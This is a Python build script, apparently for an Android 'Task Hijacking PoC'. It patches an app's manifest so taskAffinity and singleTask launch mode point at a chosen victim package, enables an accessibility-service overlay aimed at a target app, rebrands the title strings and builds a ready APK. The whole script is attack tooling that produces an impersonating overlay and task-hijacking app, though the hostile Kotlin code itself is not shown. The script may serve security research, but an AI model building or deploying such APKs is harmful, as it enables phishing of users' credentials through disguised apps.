import argparse
import re
import shutil
import subprocess
import sys
from pathlib import Path
from xml.sax.saxutils import escape


PACKAGE_PATTERN = re.compile(
    r"^[A-Za-z_][A-Za-z0-9_]*(?:\.[A-Za-z_][A-Za-z0-9_]*)+$"
)


def read_source(path):
    with path.open("r", encoding="utf-8", newline="") as source_file:
        return source_file.read()


def write_source(path, text):
    with path.open("w", encoding="utf-8", newline="") as source_file:
        source_file.write(text)


def validate_package_name(value, option_name):
    if not PACKAGE_PATTERN.fullmatch(value):
        raise RuntimeError(
            f"{option_name} 값이 올바른 패키지명 형식이 아닙니다: {value}"
        )


def change_task_affinity(manifest_text, package_name):
    pattern = r'android:taskAffinity="[^"]*"'
    replacement = f'android:taskAffinity="{package_name}"'

    new_text, count = re.subn(
        pattern,
        replacement,
        manifest_text,
        count=1
    )

    if count == 0:
        raise RuntimeError(
            "AndroidManifest.xml에서 "
            "android:taskAffinity 속성을 찾을 수 없습니다."
        )

    return new_text


def change_task_hijacking_manifest(manifest_text, enabled, package_name=None):
    launch_mode = "singleTask" if enabled else "standard"
    affinity = package_name if enabled else ""

    new_text, launch_count = re.subn(
        r'android:launchMode="[^"]*"',
        f'android:launchMode="{launch_mode}"',
        manifest_text,
        count=1
    )
    if launch_count == 0:
        raise RuntimeError(
            "AndroidManifest.xml에서 android:launchMode 속성을 찾을 수 없습니다."
        )

    return change_task_affinity(new_text, affinity)


def change_task_hijacking_enabled(activity_text, enabled):
    value = str(enabled).lower()
    pattern = r'const val TASK_HIJACKING_ENABLED\s*=\s*(?:true|false)'
    replacement = f"const val TASK_HIJACKING_ENABLED = {value}"
    new_text, count = re.subn(pattern, replacement, activity_text, count=1)
    if count == 0:
        raise RuntimeError(
            "MainActivity.kt에서 TASK_HIJACKING_ENABLED를 찾을 수 없습니다."
        )
    return new_text


def change_string_resource(strings_text, resource_name, value):
    pattern = (
        rf'(<string\s+name="{re.escape(resource_name)}"[^>]*>)'
        r'.*?'
        r'(</string>)'
    )
    escaped_value = escape(value)
    new_text, count = re.subn(
        pattern,
        lambda match: f"{match.group(1)}{escaped_value}{match.group(2)}",
        strings_text,
        count=1,
        flags=re.DOTALL
    )
    if count == 0:
        raise RuntimeError(
            f"strings.xml에서 {resource_name} 리소스를 찾을 수 없습니다."
        )
    return new_text


def change_overlay_enabled(service_text, enabled):
    value = str(enabled).lower()
    pattern = r'const val OVERLAY_ENABLED\s*=\s*(?:true|false)'
    replacement = f"const val OVERLAY_ENABLED = {value}"
    new_text, count = re.subn(pattern, replacement, service_text, count=1)
    if count == 0:
        raise RuntimeError(
            "OverlayAccessibilityService.kt에서 OVERLAY_ENABLED를 찾을 수 없습니다."
        )
    return new_text


def change_manifest_overlay_enabled(manifest_text, enabled):
    service_pattern = (
        r'(<service\s+[^>]*android:name="\.OverlayAccessibilityService"[^>]*'
        r'android:enabled=")(?:true|false)(")'
    )
    value = str(enabled).lower()
    new_text, count = re.subn(
        service_pattern,
        lambda match: f"{match.group(1)}{value}{match.group(2)}",
        manifest_text,
        count=1,
        flags=re.DOTALL
    )
    if count == 0:
        raise RuntimeError(
            "AndroidManifest.xml에서 OverlayAccessibilityService의 "
            "android:enabled 속성을 찾을 수 없습니다."
        )
    return new_text


def change_overlay_target(service_text, package_name):
    pattern = r'private const val TARGET_PACKAGE\s*=\s*"[^"]*"'
    replacement = f'private const val TARGET_PACKAGE = "{package_name}"'
    new_text, count = re.subn(pattern, replacement, service_text, count=1)
    if count == 0:
        raise RuntimeError(
            "OverlayAccessibilityService.kt에서 TARGET_PACKAGE를 찾을 수 없습니다."
        )
    return new_text


def parse_bool(value):
    normalized = value.lower()
    if normalized == "true":
        return True
    if normalized == "false":
        return False
    raise argparse.ArgumentTypeError("true 또는 false를 입력해야 합니다.")


def build(
    project_dir,
    package_name,
    task_hijacking=True,
    brand_title=None,
    brand_subtitle=None,
    overlay=None,
    overlay_target=None
):
    project_dir = Path(project_dir).resolve()

    if task_hijacking and package_name is None:
        raise RuntimeError(
            "Task Hijacking이 활성화된 경우 대상 패키지명이 필요합니다."
        )
    if package_name is not None:
        validate_package_name(package_name, "package")
    if overlay_target is not None:
        validate_package_name(overlay_target, "--overlay-target")

    manifest = (
        project_dir
        / "app"
        / "src"
        / "main"
        / "AndroidManifest.xml"
    )

    strings = (
        project_dir / "app" / "src" / "main" / "res" / "values" / "strings.xml"
    )

    overlay_service = (
        project_dir / "app" / "src" / "main" / "java" / "com"
        / "taskhijack" / "poc" / "OverlayAccessibilityService.kt"
    )

    main_activity = (
        project_dir / "app" / "src" / "main" / "java" / "com"
        / "taskhijack" / "poc" / "MainActivity.kt"
    )

    apk = (
        project_dir
        / "app"
        / "build"
        / "outputs"
        / "apk"
        / "debug"
        / "app-debug.apk"
    )

    output_dir = Path(__file__).resolve().parent / "dist"

    # 프로젝트 경로 확인
    if not project_dir.exists():
        raise RuntimeError(
            f"프로젝트 디렉터리를 찾을 수 없습니다:\n"
            f"{project_dir}"
        )

    # Manifest 확인
    if not manifest.exists():
        raise RuntimeError(
            f"AndroidManifest.xml을 찾을 수 없습니다:\n"
            f"{manifest}"
        )

    for required_file in (strings, overlay_service, main_activity):
        if not required_file.exists():
            raise RuntimeError(f"필수 파일을 찾을 수 없습니다:\n{required_file}")

    # OS에 맞는 Gradle Wrapper 선택
    if sys.platform.startswith("win"):
        gradle = project_dir / "gradlew.bat"
    else:
        gradle = project_dir / "gradlew"

    if not gradle.exists():
        raise RuntimeError(
            f"Gradle Wrapper를 찾을 수 없습니다:\n"
            f"{gradle}"
        )

    print(f"[+] Project       : {project_dir}")
    print(f"[+] Manifest      : {manifest}")
    print(f"[+] Task Hijacking: {task_hijacking}")
    print(f"[+] taskAffinity  : {package_name if task_hijacking else '(disabled)'}")
    print(f"[+] Brand title   : {brand_title if brand_title is not None else '(keep)'}")
    print(f"[+] Brand subtitle: {brand_subtitle if brand_subtitle is not None else '(keep)'}")
    print(f"[+] Overlay       : {overlay if overlay is not None else '(keep)'}")
    print(f"[+] Overlay target: {overlay_target if overlay_target is not None else '(keep)'}")

    original_manifest = read_source(manifest)
    original_strings = read_source(strings)
    original_overlay_service = read_source(overlay_service)
    original_main_activity = read_source(main_activity)

    try:
        modified_manifest = change_task_hijacking_manifest(
            original_manifest,
            task_hijacking,
            package_name
        )
        modified_main_activity = change_task_hijacking_enabled(
            original_main_activity,
            task_hijacking
        )

        modified_strings = original_strings
        if brand_title is not None:
            modified_strings = change_string_resource(
                modified_strings, "brand_title", brand_title
            )
        if brand_subtitle is not None:
            modified_strings = change_string_resource(
                modified_strings, "brand_subtitle", brand_subtitle
            )

        modified_overlay_service = original_overlay_service
        if overlay is not None:
            modified_overlay_service = change_overlay_enabled(
                modified_overlay_service, overlay
            )
            modified_manifest = change_manifest_overlay_enabled(
                modified_manifest, overlay
            )
        if overlay_target is not None:
            modified_overlay_service = change_overlay_target(
                modified_overlay_service, overlay_target
            )

        write_source(manifest, modified_manifest)
        write_source(strings, modified_strings)
        write_source(overlay_service, modified_overlay_service)
        write_source(main_activity, modified_main_activity)

        print("[+] Build configuration applied")

        # APK 빌드
        print("[+] Building APK...")

        subprocess.run(
            [str(gradle), "assembleDebug"],
            cwd=project_dir,
            check=True
        )

        # APK 존재 확인
        if not apk.exists():
            raise RuntimeError(
                f"빌드는 완료되었지만 APK를 찾을 수 없습니다:\n"
                f"{apk}"
            )

        # 결과 디렉터리 생성
        output_dir.mkdir(
            parents=True,
            exist_ok=True
        )

        output_apk = (
            output_dir
            / "TaskHijack.apk"
        )

        # APK 복사
        shutil.copy2(
            apk,
            output_apk
        )

        print()
        print("[+] Build complete")
        print(f"[+] APK: {output_apk}")

    finally:
        # 원본 Manifest 복구
        write_source(manifest, original_manifest)
        write_source(strings, original_strings)
        write_source(overlay_service, original_overlay_service)
        write_source(main_activity, original_main_activity)

        print("[+] Source files restored")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="Task Hijacking PoC APK Builder"
    )

    parser.add_argument(
        "package",
        nargs="?",
        help="Task Hijacking target package (required when enabled)"
    )

    parser.add_argument(
        "--task-hijacking",
        type=parse_bool,
        default=True,
        metavar="true|false",
        help="Enable or disable Task Hijacking functionality (default: true)"
    )

    parser.add_argument(
        "--brand-title",
        help="Override the brand_title string resource"
    )

    parser.add_argument(
        "--brand-subtitle",
        help="Override the brand_subtitle string resource"
    )

    parser.add_argument(
        "--overlay",
        type=parse_bool,
        metavar="true|false",
        help="Enable or disable overlay functionality"
    )

    parser.add_argument(
        "--overlay-target",
        help="Override OverlayAccessibilityService TARGET_PACKAGE"
    )

    parser.add_argument(
        "-p",
        "--project",
        default=".",
        help="Android project directory (default: current directory)"
    )

    args = parser.parse_args()

    try:
        build(
            args.project,
            args.package,
            args.task_hijacking,
            args.brand_title,
            args.brand_subtitle,
            args.overlay,
            args.overlay_target
        )

    except subprocess.CalledProcessError as e:
        print()
        print(f"[-] Gradle build failed: {e}")
        sys.exit(1)

    except Exception as e:
        print()
        print(f"[-] Error: {e}")
        sys.exit(1)
